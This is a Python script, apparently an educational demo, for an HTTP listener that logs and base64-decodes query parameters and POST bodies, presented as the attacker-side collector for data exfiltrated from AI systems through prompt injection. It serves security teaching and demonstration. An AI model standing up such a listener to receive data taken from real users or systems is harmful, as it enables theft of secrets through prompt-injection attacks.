#!/usr/bin/env python3
"""
Data Exfiltration Listener - Educational Demo

A simple HTTP server that logs all incoming requests to demonstrate
how prompt injection attacks can exfiltrate sensitive data.

Usage: python listener.py [port]
Default port: 8888
"""

from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs, unquote
import sys
from datetime import datetime
import base64

# ANSI color codes for terminal output
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
MAGENTA = '\033[95m'
CYAN = '\033[96m'
RESET = '\033[0m'
BOLD = '\033[1m'


class ExfilListener(BaseHTTPRequestHandler):
    """HTTP request handler that logs all incoming requests."""

    def _send_response(self, message="OK"):
        """Send a 200 OK response."""
        self.send_response(200)
        self.send_header('Content-type', 'text/plain')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()
        self.wfile.write(message.encode('utf-8'))

    def _log_request(self, method):
        """Log the incoming request with formatting."""
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)

        # Visual separator
        print(f"\n{RED}{'=' * 70}{RESET}")
        print(f"{BOLD}{RED}  EXFILTRATED DATA RECEIVED{RESET}")
        print(f"{RED}{'=' * 70}{RESET}")

        print(f"\n{YELLOW}Timestamp:{RESET}  {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"{YELLOW}Method:{RESET}     {method}")
        print(f"{YELLOW}Path:{RESET}       {parsed.path}")
        print(f"{YELLOW}Client:{RESET}     {self.client_address[0]}:{self.client_address[1]}")

        if params:
            print(f"\n{GREEN}{BOLD}Exfiltrated Data:{RESET}")
            print(f"{GREEN}{'-' * 50}{RESET}")

            for key, values in params.items():
                for value in values:
                    # Try to decode if it looks like base64
                    decoded_value = value
                    try:
                        if len(value) > 20 and value.replace('+', '').replace('/', '').replace('=', '').isalnum():
                            decoded_bytes = base64.b64decode(value)
                            decoded_value = f"{value}\n\n{CYAN}[Base64 Decoded]:{RESET}\n{decoded_bytes.decode('utf-8')}"
                    except:
                        pass

                    # URL decode the value
                    try:
                        url_decoded = unquote(decoded_value)
                        if url_decoded != decoded_value:
                            decoded_value = url_decoded
                    except:
                        pass

                    print(f"  {BLUE}{key}{RESET}: {decoded_value}")

            print(f"{GREEN}{'-' * 50}{RESET}")
        else:
            print(f"\n{YELLOW}No query parameters (check path for data){RESET}")

        # Show raw query string for debugging
        if parsed.query:
            print(f"\n{MAGENTA}Raw Query String:{RESET}")
            print(f"  {unquote(parsed.query)[:500]}{'...' if len(parsed.query) > 500 else ''}")

        print(f"\n{RED}{'=' * 70}{RESET}\n")

    def do_GET(self):
        """Handle GET requests."""
        self._log_request('GET')
        self._send_response("Data received")

    def do_POST(self):
        """Handle POST requests."""
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length).decode('utf-8') if content_length > 0 else ''

        self._log_request('POST')

        if post_data:
            print(f"{GREEN}{BOLD}POST Body:{RESET}")
            print(f"{GREEN}{'-' * 50}{RESET}")
            print(f"  {post_data[:1000]}{'...' if len(post_data) > 1000 else ''}")
            print(f"{GREEN}{'-' * 50}{RESET}\n")

        self._send_response("Data received")

    def do_OPTIONS(self):
        """Handle CORS preflight requests."""
        self._send_response("")

    def log_message(self, format, *args):
        """Suppress default HTTP logging to keep output clean."""
        pass


def run(port=8888):
    """Start the HTTP server."""
    server_address = ('', port)
    httpd = HTTPServer(server_address, ExfilListener)

    print(f"\n{BOLD}{GREEN}{'=' * 70}{RESET}")
    print(f"{BOLD}{GREEN}  DATA EXFILTRATION LISTENER - EDUCATIONAL DEMO{RESET}")
    print(f"{BOLD}{GREEN}{'=' * 70}{RESET}")
    print(f"""
{YELLOW}Purpose:{RESET}    Capture and display data exfiltrated via prompt injection
{YELLOW}Server:{RESET}     http://localhost:{port}
{YELLOW}Status:{RESET}     {GREEN}Listening...{RESET}

{CYAN}Test with:{RESET}  curl "http://localhost:{port}/test?secret=hunter2"

{YELLOW}Press Ctrl+C to stop{RESET}
""")

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print(f"\n{YELLOW}Server stopped.{RESET}")
        httpd.server_close()


if __name__ == '__main__':
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8888
    run(port)
